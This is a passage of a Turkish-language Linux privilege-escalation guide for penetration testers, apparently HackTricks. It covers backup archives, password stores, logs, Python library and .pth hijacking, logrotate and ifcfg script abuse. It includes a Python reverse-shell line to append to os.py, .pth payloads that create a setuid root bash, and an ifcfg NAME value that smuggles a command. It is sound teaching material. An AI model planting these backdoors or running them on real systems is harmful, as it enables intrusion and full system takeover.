Yedekleme dizinlerindeki okunabilir dosyaların yanı sıra **adlarında** `backup` geçen dosyaları da inceleyin: adı belirsiz ya da uzantısı şifrelenmiş bir arşiv bile eski uygulama verilerini açığa çıkarabilir. Şifrelenmiş bir arşiv yalnızca olası bir ifşa kaynağıdır. Parolanın kurtarılması, içeriğinin incelenmesi, bir uygulama karmasının kurtarılması ve bu parolanın bir Unix hesabında yeniden kullanılması doğrulanması gereken ayrı adımlardır; arşivde bir karma bulunması yerel oturum açma olanağını kanıtlamaz.

Okunabilir sanal makine yedekleri de aynı şekilde incelenmelidir. VirtualBox `.vbox` yapılandırması, bağlı `.vdi` imajlarını belirleyebilir ve şifrelenmiş disk anahtarına ilişkin meta verileri içerebilir; [VirtualBox, şifrelenmiş veri anahtarının sanal makine yapılandırmasında saklandığını belgeliyor](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Çevrimdışı disk incelemesi yapabilmek için hem yapılandırma hem de imaj erişilebilir olmalıdır. Konuk biriminde ayrıca ayrı bir anahtar gerektiren [LUKS şifreleme katmanı](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc) bulunabilir. Yetkili şifre çözme işleminden sonra bile eski betikler veya yapılandırma bir parola içerebilir; bunu yerel bir ayrıcalık yükseltme olarak nitelendirmeden önce kimlik bilgisinin bir ana makine hesabı için güncel olduğunu ve etkin `sudo` ilkesinin ayrıcalıklı bir komuta izin verdiğini doğrulayın. Pasif envanter çıkarma sırasında imajları kopyalamadan, şifrelerini çözmeden veya bağlamadan yolları ve izinleri listeleyin.

Okunabilir bir arşivi incelerken herhangi bir şeyi çıkarmadan önce içindeki öğelerin adlarını listeleyin: gizli kimlik doğrulama dosyaları, kurtarma kodu verileri veya SSH anahtarları, canlı kopyaları korumalı olsa bile mevcut olabilir. Dosya adları yalnızca bir ipucu verir; içeriği ve herhangi bir hesapta yeniden kullanılıp kullanılmadığını ayrıca doğrulayın.

Yedekleme dizinlerinde, özellikle root'un sahibi olduğu ve grup üyeliği üzerinden erişilebilen arşivlerde, **başka bir kullanıcının sahibi olduğu okunabilir arşivlere** öncelik verin. Canlı kopyası korumalı olsa bile eski bir arşiv bir yapılandırma veya kimlik doğrulama sırrı içerebilir. [Backrest](https://garethgeorge.github.io/backrest/) gibi yerel bir yedekleme arayüzü için hizmetin etkin hesabını ve daha düşük ayrıcalıklı bir kullanıcının yapılandırmasını okuyup okuyamadığını ya da arayüzde kimlik doğrulaması yapıp yapamadığını kontrol edin. [kancaları](https://garethgeorge.github.io/backrest/docs/hooks) ve [restic komut arayüzü](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto), artalan hizmetinin dosya ve komut ayrıcalıklarıyla çalışabilir; yalnızca geridöngü dinleyicisinin bulunması etkinin ne olacağını belirlemez. Backrest'in `passwordBcrypt` değeri, düz metin parola değil, [kimlik doğrulama kodunda](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go) bulunan base64 kodlu bir bcrypt karmasıdır. Açığa çıkan bir arşivi veya kullanıcı arayüzünü ayrıcalık sınırı olarak değerlendirmeden önce hizmet kimliğini, kullanılabilir kimlik bilgilerini ve ilgili plana veya depoya erişimi doğrulayın.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Parola içeren bilinen dosyalar

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) kodunu inceleyin; parola içerebilecek **çeşitli olası dosyaları arar**.\
Bunu yapmak için kullanabileceğiniz **bir başka ilginç araç** da şudur: [**LaZagne**](https://github.com/AlessandroZ/LaZagne). Windows, Linux ve Mac'te yerel bilgisayarda depolanan pek çok parolayı almak için kullanılan açık kaynaklı bir uygulamadır.

`/etc/guacamole/guacamole.properties` dosyası okunabiliyorsa, `mysql-*`, `postgresql-*` veya `sqlserver-*` veritabanı bağlantı ayarlarını inceleyin. Hesap, Guacamole JDBC tablolarını okuma yetkisine sahipse, `guacamole_connection_parameter` içinde kayıtlı SSH `username`, `password`, `private-key` veya `passphrase` değerleri bulunabilir. Bağlantı kimlikleri ve parametre adlarıyla başlayıp yalnızca ilgili satırları inceleyin; kayıtlı bir değer, yeniden kullanılabilir bir sır yerine dinamik bir belirteç veya kasa başvurusu olabilir. [Guacamole JDBC şemasına](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) ve [SSH bağlantı parametrelerine](https://guacamole.apache.org/doc/gug/configuring-guacamole.html) bakın.

[pswm parola yöneticisi](https://github.com/Julynx/pswm#usage), varsayılan olarak `~/.local/share/pswm/pswm` konumunda şifrelenmiş bir kasa depolar. Başka bir kullanıcının kasası görünüyorsa, sahipliğini ve hesabınızın kasayı gerçekten okuyup okuyamadığını kontrol edin. Yalnızca kasa yolu kimlik bilgilerini açığa çıkarmaz; ana parolasını kurtarmak, yeniden kullanılabilir bir hesap parolası bulmak ve söz konusu hesabın ayrıcalıklarını doğrulamak birbirinden ayrı adımlardır.

[Passpie'nin varsayılan veritabanı](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) `~/.passpie/` konumundadır; grup dizinlerinde bir `.keys` anahtarlığı ve şifrelenmiş `.pass` kimlik bilgisi dosyaları bulunur. Görünür bir veritabanı dizini yalnızca bir yol ipucudur: anahtara ve ilgili şifrelenmiş kayda erişimi, gerekli ana parola ifadesini ve kurtarılan bir kimlik bilgisinin daha ayrıcalıklı bir hesaba ait olup olmadığını doğrulayın. Passpie ayrıca [özel veritabanı yollarını](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases) destekler; bu nedenle varsayılan yol tüm olasılıkları kapsamaz. Otomatik numaralandırma, kimlik bilgilerini dışa aktarmadan veya anahtar materyalini yazdırmadan meta verileri listelemelidir.

### <span class="translation-source-anchor" id="logs"></span>Günlükler

Günlükleri okuyabiliyorsanız, içlerinde **ilginç/gizli bilgiler** bulabilirsiniz. Günlük ne kadar tuhafsa, o kadar ilginç olacaktır (muhtemelen).\
Ayrıca, "**kötü**" yapılandırılmış (arka kapı eklenmiş?) bazı **denetim günlükleri** , bu gönderide açıklandığı gibi, günlüklerin içine **parola kaydetmenize** olanak tanıyabilir: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Günlükleri **okumak için** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) grubu gerçekten işinize yarayacaktır.

### <span class="translation-source-anchor" id="shell-files"></span>Kabuk dosyaları

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Genel kimlik bilgisi araması/Regex

Adında "**parola**" kelimesi bulunan veya **adında** ya da **içeriğinde** geçen dosyaları da kontrol edin; günlüklerde IP adreslerini ve e-posta adreslerini, ayrıca hash regex'lerini de arayın.\
Burada bunların hepsinin nasıl yapılacağını anlatmayacağım; ancak ilgileniyorsanız [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh)'in gerçekleştirdiği son kontrolleri inceleyebilirsiniz.

## <span class="translation-source-anchor" id="writable-files"></span>Yazılabilir dosyalar

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python kütüphanesi ele geçirme

Bir Python betiğinin **nereden** çalıştırılacağını biliyorsanız ve o klasöre **yazabiliyorsanız** ya da **Python kütüphanelerini değiştirebiliyorsanız**, işletim sistemi kütüphanesini değiştirip arka kapı ekleyebilirsiniz (Python betiğinin çalıştırılacağı yere yazabiliyorsanız os.py kütüphanesini kopyalayıp yapıştırın).

**Kütüphaneye arka kapı eklemek** için os.py kütüphanesinin sonuna şu satırı eklemeniz yeterlidir (IP ve PORT değerlerini değiştirin):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>`site.addsitedir()` tarafından işlenen yazılabilir `.pth` dosyası

`site.addsitedir(DIR)` ifadesini `sys.path.append(DIR)` ile eşdeğer kabul etmeyin. Bu ifade ayrıca `DIR` içindeki tüm `*.pth` dosyalarını işler. Bir boşluk veya sekmenin ardından `import` ile başlayan bir satır, Python kodu olarak yürütülür. Yol satırları ise site dizinine göre çözümlenir ve yalnızca mevcutlarsa eklenir.<sup>[[38]](#references)</sup>

Sudo izni olan ya da başka şekilde ayrıcalıklı bir Python programının, geçerli kullanıcının veya gruplarından birinin yazabildiği bir dizinde `site.addsitedir()` çağırması ayrıcalık yükseltme imkânı doğurur. `.pth` kodu, ayrıcalıklı program içe aktarma yolunu ayarlarken, programın normal işlevi başlatılmadan önce çalışır.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Yürütülebilir `.pth` içeriği tek satıra sığmalıdır, ancak noktalı virgüller birden fazla ifadeye izin verir. Örneğin, root ayrıcalıklarıyla çalışan bir süreç setuid Bash kopyası oluşturabilir; etkili kimliğini koruması için Bash'i `-p` ile başlatın.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S` seçeneği yalnızca Python'ın otomatik `site` başlatmasını devre dışı bırakır. `site` modülünü açıkça içe aktarıp `site.addsitedir()` çağıran bir programı korumaz. Saldırganın yazabildiği dizinleri ayrıcalıklı içe aktarma yollarından kaldırın; dizinin ve içindeki `.pth` dosyalarının yalnızca ayrıcalıklı yöneticiye ait olduğundan ve yalnızca onun tarafından yazılabildiğinden emin olun.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Logrotate istismarı

Ayrıcalıklı bir `logrotate` işi, döndürme sırasında düşük ayrıcalıklı bir kullanıcının değiştirebildiği veya yönlendirebildiği bir dizinin altındaki günlüğü gerçekten döndürdüğünde, kullanıcılar arası dosya yazma yolu oluşturabilir. Tek başına yazılabilir bir günlük yalnızca bir ipucudur. Etkin kuralı ve `create`, `olddir` ve `su` yönergelerini; zamanlayıcının etkin kimliğini; günlüğün üst dizinindeki yazma ve arama izinlerini; ayrıca kurulu derlemenin ve politikanın hedef değişikliğine izin verip vermediğini doğrulayın. Başlangıç dosyasına yazmanın komut yürütmeye dönüşmesi için daha sonra ayrıcalıklı bir kabuğun da ortaya çıkan dosyayı yüklemesi gerekir. Döndürmeyi tetiklemeden veya yarış durumunu denemeden zamanlamayı, kuralı, sürümü/paketlemeyi ve yol meta verilerini inceleyin.

> [!TIP]
> İstismar edilebilirlik için eşik olarak yalnızca `3.18.0` sürümünü veya başka herhangi bir sürüm dizesini esas almayın. [Upstream değişiklik günlüğünde](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) birden fazla sürümde dizin ve sembolik bağ güvenliğinin güçlendirildiği belirtiliyor; dağıtımlar da düzeltmeleri geriye taşıyabilir. [Upstream kılavuzu](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in), root ayrıcalıklarıyla ayrıcalıksız kullanıcıların denetimindeki dizinlerdeki günlükler döndürülürken `su` kullanılmasını önerir; etkin kuralı ve gerçek davranışı doğrulayın.

Güvenlik açığı hakkında daha ayrıntılı bilgi şu sayfada bulunabilir: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Bu güvenlik açığını [**logrotten**](https://github.com/whotwagner/logrotten) ile istismar edebilirsiniz.

Bu güvenlik açığı [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx günlükleri)** ile çok benzerdir. Bu nedenle günlükleri değiştirebildiğinizi fark ettiğinizde, bu günlükleri kimin yönettiğini ve günlükleri sembolik bağlantılarla değiştirerek ayrıcalıklarınızı yükseltip yükseltemeyeceğinizi kontrol edin.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Güvenlik açığı başvurusu:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Daha düşük ayrıcalıklı bir kullanıcı bir `ifcfg-*` dosyasını oluşturabiliyor veya değiştirebiliyorsa **ve** ayrıcalıklı bir ağ etkinleştirme yolu bu dosyayı okuyacaksa, bu dosya incelenmeye değer bir ipucudur. Etkin dosya ve dizin izinlerini, seçili arayüzü, kurulu `ifup`/`ifdown` uygulamasını ve bunu kimin çalıştırdığını doğrulayın. Tek başına yazılabilir bir dosya, kodun çalıştırılmasına neden olmaz. [Red Hat'in RHEL 7 ağ kılavuzu](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files), eski ağ betikleriyle NetworkManager'ı birbirinden ayırır: ikincisi, birincisini kendiliğinden tetiklemez. [RHEL 8 belgelerinde](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) varsayılan `ifup`/`ifdown` komutlarının NetworkManager'ı kullandığı, isteğe bağlı eski paketinse kabuk betikleri sağladığı belirtilir.

Ayrıcalıklı eski betiklerin gerçekten kullanıldığı bir sistemde, tırnak içine alınmamış ve kabuk tarafından kaynak olarak yüklenen bir `ifcfg-*` ataması (örneğin `NAME=`) kod yürütme sınırını aşabilir. Kesin ayrıştırıcıyı, değeri ve etkinleştirme yolunu doğrulayın; dosya adından veya NetworkManager'ın varlığından yola çıkarak kabuk yorumlamasının gerçekleştiğini varsaymayın. Çağıranın girdisini bir `ifcfg-*` dosyasına yazıp ardından eski `ifup` komutunu çağıran, sudo ile çalıştırılmasına izin verilen bir sarmalayıcı; çağıran dosyayı doğrudan düzenleyemese bile bu sınırı aşmak için ayrı bir yol oluşturur.

Örneğin: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Network ile /bin/id arasındaki boşluğa dikkat edin_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd ve rc.d**

`/etc/init.d` dizini, **klasik Linux hizmet yönetimi sistemi** olan System V init (SysVinit) için **betiklere** ev sahipliği yapar. Bu dizin, hizmetleri `start`, `stop`, `restart` ve bazen `reload` için betikler içerir. Bunlar doğrudan veya `/etc/rc?.d/` içinde bulunan sembolik bağlantılar aracılığıyla çalıştırılabilir. Red Hat sistemlerinde alternatif bir yol `/etc/rc.d/init.d`'dir.

Öte yandan, `/etc/init`, hizmet yönetimi görevleri için yapılandırma dosyaları kullanan, Ubuntu'nun sunduğu daha yeni bir **hizmet yönetimi sistemi** olan **Upstart** ile ilişkilidir. Upstart'a geçişe rağmen, Upstart'taki uyumluluk katmanı sayesinde SysVinit betikleri Upstart yapılandırmalarının yanında kullanılmaya devam eder.

**systemd** , isteğe bağlı arka plan programı başlatma, otomatik bağlama yönetimi ve sistem durumu anlık görüntüleri gibi gelişmiş özellikler sunan modern bir başlatma ve hizmet yöneticisi olarak öne çıkar. Dosyaları dağıtım paketleri için `/usr/lib/systemd/` dizininde, yönetici değişiklikleri içinse `/etc/systemd/system/` dizininde düzenleyerek sistem yönetimi sürecini kolaylaştırır.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Diğer Yöntemler

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS ile ayrıcalık yükseltme


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Kısıtlı kabuklardan kaçış


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android root erişim çerçeveleri: yönetici kanalı suistimali

Android root erişim çerçeveleri, ayrıcalıklı çekirdek işlevlerini kullanıcı alanındaki bir yöneticiye sunmak için yaygın olarak bir sistem çağrısını kancalar. Zayıf yönetici kimlik doğrulaması (ör. FD sırasına dayalı imza denetimleri veya zayıf parola düzenleri), yerel bir uygulamanın yönetici kimliğine bürünerek zaten root erişimi olan cihazlarda root ayrıcalıklarını yükseltmesine olanak sağlayabilir. Daha fazla bilgi ve istismar ayrıntıları için:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Düzenli ifade tabanlı exec aracılığıyla VMware Tools hizmet keşfi LPE (CWE-426) (CVE-2025-41244)

VMware Tools/Aria Operations'taki düzenli ifadeye dayalı hizmet keşfi, işlem komut satırlarından bir ikili dosya yolu çıkarıp bunu ayrıcalıklı bir bağlamda -v ile çalıştırabilir. İzin verici kalıplar (ör. \S, kullanılması), yazılabilir konumlarda (ör. /tmp/httpd) saldırgan tarafından yerleştirilmiş dinleyicilerle eşleşebilir ve root olarak kod yürütülmesine yol açabilir (CWE-426 Güvenilmeyen Arama Yolu).<sup>[[27]](#references)</sup>

Daha fazla bilgi ve diğer keşif/izleme yığınlarına uygulanabilecek genelleştirilmiş bir örüntü için:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Çekirdek Güvenlik Korumaları

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Daha fazla yardım

[Sabit impacket ikilileri](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix Ayrıcalık Yükseltme Araçları

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Linux yerel ayrıcalık yükseltme vektörlerini bulmak için en iyi araç:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(-t seçeneği)\
**Enumy**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix Ayrıcalık Yükseltme Denetimi:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux Yetki Denetleyicisi:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Linux ve Mac'teki çekirdek güvenlik açıklarını listeleyin [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Linux Exploit Önericisi:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (fiziksel erişim):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Daha fazla betiğin derlemesi**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [0xdf – HTB Planning (Crontab kullanıcı arayüzü ayrıcalık yükseltmesi, zip -P kimlik bilgilerinin yeniden kullanımı)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: cron tarafından çalıştırılan izleyici için sahte .text_sig yükü](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Mahalle Gözetimi Atlatması (sudo env_keep PATH ele geçirme)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Temel Linux Yetki Yükseltme](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux Yetki Yükseltme Kılavuzu](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Saldır ve Savun: 2016 Linux Yetki Yükseltme Teknikleri](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Hiç kimse komut yürütülmesini beklemez!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Linux Yetki Yükseltme)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Laboratuvar Alıştırmaları Çözüm Rehberi - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Linux'ta Yetki Yükseltme için İpuçları ve Püf Noktaları](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Linux sayımlama ve yetki yükseltme aracı](https://github.com/rtcrowley/linux-private-i)
- [14] [Soket nedir?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) çözüm yazısı](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [D-BUS'a bağlanın](https://www.linuxjournal.com/article/7744)
- [17] [SUID çalıştırılabilir dosyalarıyla Linux'ta yetki yükseltme](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Bölüm 2 – Linux Yetki Yükseltme](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Linux'ta ACL'leri yönetme](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [network-scripts üzerinden Redhat/CentOS'ta root yetkisi](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd nedir?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (günlükler üzerinden bash aritmetik enjeksiyonu, genel zincir)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash Kılavuzu – BASH_ENV (etkileşimsiz başlangıç dosyası)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Ortamı (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR sembolik bağlantısıyla yetki yükseltme)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup cron kopyalama → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Adını siz koyun, VMware onu yükseltir (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo Chroot Yetki Yükseltme](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462 ve CVE-2025-32463 Sudo yetki yükseltme güvenlik açıkları](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Göz atıldı](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC Depo Dizinleri](https://peps.python.org/pep-3147/)
- [32] [Python importlib belgeleri](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit sorunu #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsec tarafından atılan tweet](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linux'ta parolaları kaydetme](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Logrotate Yarış Durumunun Ayrıntıları](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 belgeleri – `site` ve yol yapılandırma dosyaları](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
